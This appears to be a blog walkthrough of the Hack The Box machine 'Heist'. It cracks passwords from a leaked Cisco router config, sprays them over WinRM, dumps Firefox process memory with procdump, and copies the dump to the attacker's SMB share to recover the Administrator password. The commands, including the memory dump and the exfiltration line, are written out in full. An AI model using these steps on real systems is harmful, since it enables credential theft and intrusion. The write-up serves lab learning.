---
title: "Hackthebox Heist Walkthrough"
description: "Hackthebox Heist Walkthrough"
date: 2026-11-28 10:25:40 +0530
categories: [Walkthrough]
tags: [hackthebox,Heist,Walkthrough,Windows]
image :
    path : /assets/img/heist/banner.png
---

- Heist is a Windows Easy Level Machine . a support portal leaks a Cisco router config , i decrypt the type-7 and crack the type-5 passwords , spray them over WinRM to land as a user , and then dump a running Firefox process to recover the Administrator password .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.96.157 --min-rate=5000 -oN heist.nmap

80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: Support Login Page
135/tcp   open  msrpc
445/tcp   open  microsoft-ds
5985/tcp  open  winrm
```

- a support login page on IIS and WinRM open . the login page lets me in as a guest / view an existing issue .

![](/assets/img/heist/20251220141610.png)
![](/assets/img/heist/20251220141711.png)

- the ticket is from a user "Hazard" who attached a Cisco IOS config file while complaining about his router .

```
http://10.129.96.157/attachments/config.txt
```

- the config has three sets of credentials : two Cisco type-7 passwords and one type-5 `enable secret` .

```
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- type-7 is reversible encryption , not a hash , so it decrypts instantly with any online or offline tool .

![](/assets/img/heist/20251220141926.png)
![](/assets/img/heist/20251220141942.png)

```
$uperP@ssword
Q4)sJu\Y8qz*A3?d
```

- the `enable secret 5` is a salted MD5 , so that one gets cracked with hashcat .

![](/assets/img/heist/20251220142113.png)

```
$ hashcat -m 500 hash.txt rockyou.txt --show
$1$pdQG$o8nrSzsGXeaduXrjlvKc91:stealth1agent
```

- now i build a username list ( the names on the box plus the Cisco usernames ) and a password list from everything i recovered , and spray it over WinRM .

![](/assets/img/heist/20251220143804.png)
![](/assets/img/heist/20251220143830.png)
![](/assets/img/heist/20251220143858.png)

```
$ nxc winrm 10.129.96.157 -u user.txt -p password.txt
WINRM  10.129.96.157  5985  SUPPORTDESK  [+] SupportDesk\Chase:Q4)sJu\Y8qz*A3?d (Pwn3d!)
```

- Chase reuses the decrypted type-7 password . i log in with evil-winrm and grab the user flag .

![](/assets/img/heist/20251220144231.png)

```
*Evil-WinRM* PS C:\Users\Chase\Documents> type ../Desktop/user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- a `todo.txt` on Chase's desktop mentions fixing the router config , and there's a Firefox process running . a browser left open on an admin login is worth dumping .

```
*Evil-WinRM* PS C:\Users\Chase\Desktop> get-process -name firefox
```

- i upload procdump , dump the main firefox process , and ship the dump back to my box over an SMB share .

```
*Evil-WinRM* PS C:\> .\procdump64.exe -ma 6332 firefox.dmp -accepteula
*Evil-WinRM* PS C:\> copy firefox.dmp \\10.10.14.69\loot
```

- running `strings` on the dump and grepping for the login finds the Administrator password in a URL that was typed into the support app .

![](/assets/img/heist/20251220152441.png)

```
$ strings firefox.dmp | grep login_password
login.php?login_username=admin@support.htb&login_password=4dD!5}x/re8]FBuZ&login=
```

- that password is also the local Administrator password . i log in with evil-winrm as Administrator and read root , then dump the SAM for good measure .

![](/assets/img/heist/20251220152613.png)

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> type ../desktop/root.txt
```

- Heist done . a leaked Cisco config gave crackable passwords , one of them worked over WinRM , and dumping a running browser process coughed up the Administrator credentials . never leave a browser signed in on a box .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
